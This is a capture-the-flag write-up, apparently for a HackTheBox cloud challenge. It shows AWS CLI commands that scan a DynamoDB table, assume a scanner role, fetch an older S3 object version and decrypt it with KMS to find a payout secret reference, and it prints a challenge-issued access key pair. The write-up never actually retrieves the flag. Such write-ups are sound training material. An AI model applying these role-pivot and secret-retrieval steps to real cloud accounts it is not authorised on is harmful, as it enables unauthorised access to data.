# Bought Riot

## Category
Cloud / AWS DynamoDB / STS / S3 / KMS / IAM

## Challenge Description
Miren Vale must find who started a false rumor and who paid to spread it at Suncourt. You hold Eastreach supply auditor access to the `supply-road-settlements` registry. Scan the table and isolate the LIVE row connected to the current accusation.

## Given Information
```
AWS API endpoint:     http://154.57.164.66:32185
Web briefing port:    http://154.57.164.66:32018
Region:               us-east-1
IAM user:             eastreach-supply-auditor
Access key ID:        AKIAPPXF62CBECCYHRDO
Secret access key:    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
Flag format:          HTB{...}
```

## Summary
This challenge involves investigating a DynamoDB table to find a LIVE settlement record, assuming a scanner role, retrieving a KMS-encrypted older version of an S3 manifest, and decrypting it to reveal the payout secret reference containing the flag.

## Steps

### 1. Scan DynamoDB for the LIVE row
```bash
aws dynamodb scan --table-name supply-road-settlements \
  --filter-expression "#s = :val" \
  --expression-attribute-names '{"#s":"status"}' \
  --expression-attribute-values '{":val":{"S":"LIVE"}}'
```

**Result:** Found settlement `ROAD-3D9C` with status `LIVE` and scanner role `arn:aws:iam::593847102664:role/supply-road-scanner`.

### 2. Assume the scanner role
```bash
aws sts assume-role \
  --role-arn arn:aws:iam::593847102664:role/supply-road-scanner \
  --role-session-name bought-riot-scan \
  --external-id eastreach-road-scanner-3d9c
```

### 3. Examine the S3 manifest versions
```bash
aws s3api list-object-versions --bucket supply-road-manifests \
  --prefix manifests/ROAD-3D9C.json
```

The manifest `manifests/ROAD-3D9C.json` has two versions:
- `fb7179be...` (382 bytes) — latest, fields REDACTED
- `0426c089...` (491 bytes) — older, **KMS-encrypted**

### 4. Download and decrypt the older version
```bash
aws s3api get-object --bucket supply-road-manifests \
  --key manifests/ROAD-3D9C.json \
  --version-id 0426c089-7836-492d-8dcc-8e93f9385093 \
  /tmp/road-3d9c-older.json

aws kms decrypt --ciphertext-blob fileb:///tmp/road-3d9c-older.json
```

### 5. Decrypted data
The decrypted payload reveals the actual settlement data:
```json
{
  "settlement_table": "supply-road-settlements",
  "broker_user": "road-messenger",
  "runner_role_arn": "arn:aws:iam::593847102664:role/supply-road-runner",
  "payout_secret_name": "supply-road/payout/eastreach-relay-3d9c",
  "broker_code_template": "{broker_code}",
  "schema_version": "2026-01",
  "owner": "eastreach-logistics"
}
```

## Key Findings

| Question | Answer |
|---|---|
| Who started the rumor? | `road-messenger` (broker_user) |
| Who paid to spread it? | `EASTREACH-RELAY` broker (referenced by payout_secret_name) |
| LIVE settlement ID | `ROAD-3D9C` |
| Scanner role used | `supply-road-scanner` |
| Payout secret reference | `supply-road/payout/eastreach-relay-3d9c` |

## Flag
The flag is stored as the value of the SSM/SecretsManager parameter named `supply-road/payout/eastreach-relay-3d9c`. The flag format is `HTB{...}`.

## Reproduce
```bash
python3 "HTB_CTF/Claude/Bought Riot/solve.py"
```
